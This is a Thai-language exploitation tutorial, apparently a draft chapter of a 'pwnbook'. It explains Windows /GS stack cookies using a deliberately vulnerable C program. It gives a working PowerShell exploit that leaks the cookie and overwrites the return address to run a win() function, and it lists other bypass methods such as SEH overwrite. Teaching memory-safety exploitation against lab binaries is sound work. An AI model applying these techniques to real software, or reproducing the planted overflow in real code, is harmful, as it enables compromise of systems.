---
title: /GS Bypass (Stack Cookie)
order: 80
draft: true
description: เลิกใส่ /GS- กันได้แล้ว มาดูว่า Stack Cookie ของ Windows ทำงานยังไง และ เราจะผ่านมันไปได้ยังไง
cover: /images/pwnbook/windows/stack-based/gs-bypass/cover.png
downloads:
  - name: win-gs.zip
    url: /downloads/pwnbook/windows/win-gs.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

# บทนำ

บทที่แล้วเราเลิกปิด `ASLR` กันไปแล้ว บทนี้ถึงตาของ flag อีกตัวที่ผมแอบใส่มาตลอดครับ นั่นก็คือ **`/GS-`**

`/GS` คือ `Stack Cookie` ของ Windows หรือ ที่ฝั่ง Linux เรียกว่า `Stack Canary` นั่นเอง และ `MSVC` **เปิดให้ตั้งแต่ต้น** โดยที่เราไม่ต้องสั่งอะไรเลย

idea เหมือนกันทุกอย่างครับ วางค่าสุ่มไว้ระหว่าง buffer กับ `Return Address` ถ้า overflow ไปถึง `Return Address` ก็ต้องเขียนทับค่านี้ไปด้วย แล้วก่อน `ret` ก็เช็คว่าค่ายังเหมือนเดิมไหม

แต่รายละเอียดข้างในต่างจาก Linux อยู่หลายจุด ซึ่งบางจุดก็ทำให้เรา **ง่ายขึ้น** ด้วยซ้ำ ^^

----
# โจทย์

```c {7-11,15,17}
// gs.c
#include <stdio.h>
#include <stdlib.h>
#include <io.h>
#include <fcntl.h>
#include <windows.h>

void win() {
    puts("you win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

void echo() {
    char buf[32];
    int n = _read(0, buf, 0x100);       // [1] buf มี 32 แต่อ่านได้ถึง 0x100 และ ไม่เติม null
    if (n <= 0) ExitProcess(0);
    printf("you said: %s\n", buf);      // [2] %s print ไปจนกว่าจะเจอ null
}

int main() {
    int i;
    setvbuf(stdout, NULL, _IONBF, 0);
    _setmode(0, _O_BINARY);
    _setmode(1, _O_BINARY);

    puts("say something (3 times)");
    for (i = 0; i < 3; i++)
        echo();
    puts("bye!");
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /Od /Zi gs.c /Fe:gs.exe /link /DYNAMICBASE:NO /FIXED /DEBUG
```

ไม่มี `/GS-` แล้วนะครับ (ส่วน `ASLR` ผมขอปิดไว้ก่อน จะได้โฟกัสกันทีละเรื่อง)

โปรแกรมให้เราพิมพ์อะไรก็ได้ 3 รอบ แล้วมันจะพูดตามกลับมา `buf` มี 32 bytes แต่ `_read` อ่านได้ถึง `0x100` bytes ลองส่ง `A` ไป 64 ตัวแบบที่เคยทำดูครับ

```text title="PowerShell"
PS C:\pwn> cmd /c "gs.exe < gs_crash.bin"; "exit code = 0x{0:x}" -f $LASTEXITCODE
say something (3 times)
you said: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA0
exit code = 0xc0000409
```

`0xC0000409` (`STATUS_STACK_BUFFER_OVERRUN`) ครับ โปรแกรมไม่ได้พังเพราะกระโดดไป `0x4141414141414141` เหมือนทุกที แต่ **โดนปิดทิ้งเองก่อนจะได้ `ret` ด้วยซ้ำ**

# /GS ทำอะไรกับ function ของเรา

```text title="WinDbg"
0:000> uf gs!echo
gs!echo:
00000001`40001040 4883ec58        sub     rsp,58h
00000001`40001044 488b0535f00600  mov     rax,qword ptr [gs!__security_cookie (00000001`40070080)]
00000001`4000104b 4833c4          xor     rax,rsp
00000001`4000104e 4889442448      mov     qword ptr [rsp+48h],rax
...
00000001`4000108b 488b4c2448      mov     rcx,qword ptr [rsp+48h]
00000001`40001090 4833cc          xor     rcx,rsp
00000001`40001093 e8e8010000      call    gs!__security_check_cookie (00000001`40001280)
00000001`40001098 4883c458        add     rsp,58h
00000001`4000109c c3              ret
```

compiler แอบเติมโค้ดให้เรา 2 ช่วงครับ

**ตอนเข้า function** → หยิบค่าจากตัวแปร global ชื่อ `__security_cookie` มา **`xor` กับ `rsp`** แล้วเก็บไว้ที่ `rsp+0x48`

**ก่อน `ret`** → หยิบค่าที่ `rsp+0x48` กลับมา `xor` กับ `rsp` อีกรอบ แล้วส่งให้ `__security_check_cookie` เทียบกับ `__security_cookie` ถ้าไม่ตรงก็ปิดโปรแกรมทันทีด้วย `0xC0000409`

```stack title="Stack ของ echo() เมื่อเปิด /GS"
rsp+0x20 | n | ตัวแปรธรรมดา ถูกย้ายมาอยู่ใต้ buffer
* rsp+0x28 | buf[32] | offset 0
! rsp+0x48 | Stack Cookie = `__security_cookie ^ rsp` | offset 32
rsp+0x50 | (ที่ว่าง 8 bytes) | offset 40
! rsp+0x58 | Return Address → main+0x69 | offset 48
```

แค่ทฤษฎีเฉย ๆ อาจจะไม่เห็นภาพ เรามาดูของจริงกันดีกว่าครับ ผมวาง breakpoint ไว้หลังจากที่ cookie ถูกเก็บลง Stack แล้ว (`bp gs!echo+0x13`)

![cookie](/images/pwnbook/windows/stack-based/gs-bypass/gs-cookie.png "Stack Cookie ใน `WinDbg`")

- `__security_cookie` (ตัวแม่) = `00002ff5d134e974`
- `rsp` = `000000000014fe50`
- เอาสองตัวมา `xor` กัน = `00002ff5d1201724`
- ค่าที่ `rsp+48` = `00002ff5d1201724` ตรงกันเป๊ะครับ

## ต่างจาก Linux ตรงไหน

| | Linux (`Stack Canary`) | Windows (`/GS`) |
|:---|:---|:---|
| ตัวแม่เก็บไว้ที่ | `fs:[0x28]` (ใน `TLS`) | `__security_cookie` (ใน `.data` ของ module) |
| ค่าบน Stack | ตัวแม่ตรง ๆ เหมือนกันทุก function | ตัวแม่ `xor rsp` **ไม่เหมือนกันในแต่ละ function** |
| Byte ล่างสุด | เป็น `00` เสมอ (กัน `%s` leak) | **สุ่มทั้งหมด** |
| 2 bytes บนสุด (64-bit) | สุ่ม | เป็น `0000` เสมอ |
| สุ่มใหม่เมื่อไหร่ | ทุกครั้งที่รัน | ทุกครั้งที่รัน |
| ถ้าไม่ตรง | `*** stack smashing detected ***` | ปิดเงียบ ๆ ด้วย `0xC0000409` |

เห็นอะไรไหมครับ ? 👀

บน Linux byte แรกของ canary เป็น `00` เสมอ เพื่อกันไม่ให้ `%s` หรือ `puts` print มันออกมาได้ แต่ **cookie ของ Windows ไม่มี null นำหน้า** เพราะฉะนั้นแล้วถ้ามี `%s` ที่อ่านเลย buffer ออกมาได้ cookie ก็หลุดออกมาตรง ๆ เลย

> [!NOTE] `/GS` ไม่ได้ใส่ให้ทุก function
> compiler จะใส่ cookie ให้เฉพาะ function ที่มันคิดว่าเสี่ยงครับ เช่น มี array ที่ใหญ่กว่า 4 bytes function ที่มีแต่ตัวแปรธรรมดาจะไม่มี cookie เลย \
> นอกจากนั้น `/GS` ยัง **ย้าย buffer ไปอยู่ติดกับ cookie** และ ย้ายตัวแปรอื่นลงไปอยู่ข้างล่าง (เหมือน `n` ในรูปข้างบน) เราเลย overflow ไปทับตัวแปร local ตัวอื่นไม่ได้ด้วย

# วิธีที่ 1: Leak cookie แล้วเขียนกลับ

`/GS` เช็คแค่ว่า "ค่าที่ `rsp+0x48` ยังเหมือนเดิมไหม" เพราะฉะนั้นแล้วถ้าเรารู้ค่านั้น เราก็แค่ **เขียนค่าเดิมกลับลงไป** ตอน overflow เท่านั้นเองครับ

ท่าเดียวกับบท [ASLR Bypass](/pwnbook/windows/stack-based/aslr-bypass/) เลย ดูที่ `[1]` กับ `[2]` ในโจทย์ `_read` ไม่เติม null และ `%s` print ไปเรื่อย ๆ ถ้าเราส่ง `A` ไป **32 ตัวพอดี** ให้ชนกับ cookie...

```stack title="ส่ง A ไป 32 ตัว"
* rsp+0x28 | AAAAAAAA x 4 | `%s` เริ่ม print จากตรงนี้
! rsp+0x48 | 24 17 20 d1 f5 2f 00 00 | cookie หลุดออกมาด้วย จนเจอ `00`
```

> 🤔 แต่ cookie มัน `xor` กับ `rsp` ไว้นี่ เราต้องรู้ `rsp` ด้วยไหม ?

ไม่ต้องครับ! เราไม่ได้อยากรู้ค่าของตัวแม่เลย เราแค่อยากได้ **ค่าที่อยู่บน Stack ตรงนั้น** ซึ่งก็คือสิ่งที่เรา leak มาได้พอดี และ `echo()` ถูกเรียกจากที่เดิมใน `main` ทุกรอบ `rsp` เลยเท่าเดิม ค่าบน Stack ก็เท่าเดิมด้วย

> [!IMPORTANT] ต้อง leak และ โจมตีใน Process เดียวกัน
> ตรงนี้ไม่เหมือน `ASLR` นะครับ `__security_cookie` ถูกสุ่มใหม่ **ทุกครั้งที่รันโปรแกรม** ไม่ใช่ตอน Boot \
> เราเลย leak ในรอบแรกแล้วปิดโปรแกรมไปรันใหม่ไม่ได้ ต้องคุยกับโปรแกรมตัวเดิมให้จบในรอบเดียว โจทย์นี้ถึงต้องรับ input ทาง `stdin` ได้หลายรอบ

## Exploit

เพราะเราต้องคุยโต้ตอบกับโปรแกรม รอบนี้ PowerShell ของเราเลยต้องเปิด `gs.exe` ขึ้นมาเอง แล้วต่อ `stdin` / `stdout` เข้ามาหาตัวเอง (เหมือน `process()` ของ `pwntools`)

```powershell title="exploit.ps1"
function p64([Int64]$v) { [BitConverter]::GetBytes($v) }

# เปิด gs.exe แล้วต่อท่อ stdin/stdout เข้ามาหาเรา
$psi = New-Object Diagnostics.ProcessStartInfo "C:\pwn\gs.exe"
$psi.UseShellExecute = $false
$psi.RedirectStandardInput = $true
$psi.RedirectStandardOutput = $true
$p = [Diagnostics.Process]::Start($psi)
$stdin  = $p.StandardInput.BaseStream
$stdout = $p.StandardOutput.BaseStream

function send([byte[]]$b) { $stdin.Write($b, 0, $b.Length); $stdin.Flush() }
function recv { Start-Sleep -Milliseconds 300; $b = New-Object byte[] 4096; $n = $stdout.Read($b, 0, 4096); ,$b[0..($n - 1)] }

recv | Out-Null                             # "say something (3 times)"

# [1] รอบแรก: ถม "A" 32 ตัวให้ชน cookie พอดี แล้วให้ %s print มันออกมา
send ([byte[]](,0x41 * 32))
$out = recv                                 # "you said: " (10) + "A" x 32 + cookie + "\n"
$raw = New-Object byte[] 8                  # byte ที่ไม่ได้ออกมาคือ 00
[Array]::Copy($out, 42, $raw, 0, $out.Length - 43)
$cookie = [BitConverter]::ToInt64($raw, 0)
"cookie on stack = 0x{0:x}" -f $cookie

# [2] รอบสอง: overflow เหมือนเดิม แต่วาง cookie กลับไว้ที่เดิม
$payload  = [byte[]](,0x41 * 32)
$payload += p64 $cookie                     # cookie ค่าเดิมเป๊ะ
$payload += [byte[]](,0x42 * 8)             # ที่ว่าง 8 bytes
$payload += p64 0x14000109c                 # ret (จัด Stack ให้ตรง 16 bytes)
$payload += p64 0x140001000                 # win
send $payload
Start-Sleep -Milliseconds 500
[Text.Encoding]::ASCII.GetString((recv)) -replace "[^\x20-\x7e\n]", "."
```

```payload title="payload รอบที่สอง"
mark: 32 = cookie
mark: 48 = return address
"A" * 32 | `buf` #dim
p64(cookie) | ค่าที่ leak มา วางกลับที่เดิม #green
"B" * 8 | ที่ว่าง #dim
p64(0x14000109c) | `ret` #gold
p64(0x140001000) | `win` #red
```

![calc](/images/pwnbook/windows/stack-based/gs-bypass/gs-calc.png "overflow ตรง ๆ โดนจับ แต่พอวาง cookie กลับที่เดิมก็ผ่าน")

`you win!` และ `calc.exe` ก็เด้งขึ้นมาครับ ^^ `/GS` ไม่รู้ตัวเลยว่าโดน overflow เพราะ cookie ยังเป็นค่าเดิมทุก bit

> [!WARNING]
> ถ้าโชคร้าย cookie รอบนั้นดันมี `00` อยู่ตรงกลาง `%s` จะหยุดก่อนแล้วเราจะได้ cookie มาไม่ครบ ก็แค่รันใหม่อีกรอบครับ (ส่วน `00` ที่อยู่ท้าย ๆ script ของเราเติมให้เองอยู่แล้ว)

# วิธีที่ 2: ไม่ต้องรอให้ถึง ret

`/GS` มีจุดอ่อนใหญ่อยู่ข้อนึงครับ คือมัน **เช็คแค่ตอน function กำลังจะ return**

เพราะฉะนั้นแล้วถ้าเราทำให้โปรแกรมกระโดดไปที่อื่น **ก่อน** จะถึงตรงนั้น cookie จะพังยับแค่ไหนก็ไม่มีใครมาเช็ค

และ เราทำแบบนั้นไปแล้วด้วยครับ ในบท [SEH Overwrite](/pwnbook/windows/stack-based/seh-overwrite/) ถ้ายังจำกันได้ `player.exe` ตัวนั้น **ไม่ได้ compile ด้วย `/GS-`** นะ

```flow title="SEH Overwrite ข้าม /GS ไปได้ยังไง"
overflow ยาว ๆ | เขียนทับ cookie, SEH Record และ ทะลุไปจนสุด Stack
! Access Violation | exception เกิดขึ้นกลาง function
* Exception Handler ของเรา | Windows เรียก Handler ที่เราเขียนทับไว้
--- ไม่เคยมาถึงตรงนี้
+ __security_check_cookie | เลยไม่มีใครรู้ว่า cookie พัง
```

นี่คือเหตุผลที่ `SEH Overwrite` ดังมากในยุค 32-bit ครับ มันคือ `/GS` bypass ที่ไม่ต้อง leak อะไรเลย (แล้ว Microsoft ถึงต้องออก `SafeSEH` กับ `SEHOP` ตามมาปิด)

# วิธีอื่น ๆ

| วิธี | idea |
|:---|:---|
| **เขียนข้าม cookie** | ถ้าช่องโหว่เป็นแบบเลือกตำแหน่งเขียนได้ (เช่น `buf[index] = value`) ก็เขียนที่ `Return Address` ตรง ๆ โดยไม่แตะ cookie เลย |
| **function ที่ไม่มี cookie** | function ที่ไม่มี array เลย, array ของ pointer หรือ struct เล็ก ๆ compiler อาจจะไม่ใส่ cookie ให้ |
| **เขียนทับตัวแม่** | ถ้ามี Arbitrary Write ก็เขียนทับ `__security_cookie` ใน `.data` ให้เป็นค่าที่เรารู้ไปเลย |
| **ทับของที่อยู่เหนือ `Return Address`** | argument ที่เป็น pointer หรือ object ของ function ที่เรียกเรามา ถ้ามันถูกใช้ก่อน `ret` ก็ควบคุมโปรแกรมได้ก่อน cookie ถูกเช็ค |

# สรุป

- `/GS` คือ `Stack Canary` ของ Windows เปิดให้ตั้งแต่ต้น และ ค่าบน Stack คือ `__security_cookie ^ rsp`
- มัน **ไม่มี null byte นำหน้า** เหมือน Linux ถ้ามีช่องให้อ่านเลย buffer ได้ cookie ก็หลุด
- cookie สุ่มใหม่ทุกครั้งที่รัน ต้อง leak และ โจมตีใน Process เดียวกัน
- มันเช็คแค่ตอน `ret` ถ้าคุมโปรแกรมได้ก่อนหน้านั้น (เช่น ผ่าน `SEH`) ก็ไม่ต้องสนใจมันเลย

ไฟล์ทั้งหมดอยู่ใน `win-gs.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
